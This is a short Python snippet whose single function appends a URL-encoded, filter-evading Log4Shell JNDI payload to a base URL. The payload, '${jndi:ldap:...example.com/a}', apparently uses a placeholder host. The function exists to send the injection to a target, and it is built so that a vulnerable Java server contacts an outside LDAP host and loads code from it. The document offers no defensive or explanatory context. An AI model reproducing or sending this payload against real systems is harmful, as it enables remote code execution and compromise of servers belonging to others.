import requests

def build_url(base):
    return base + "/$%7Bjndi:ldap:$%7B::-/%7D/example.com/a%7D/"
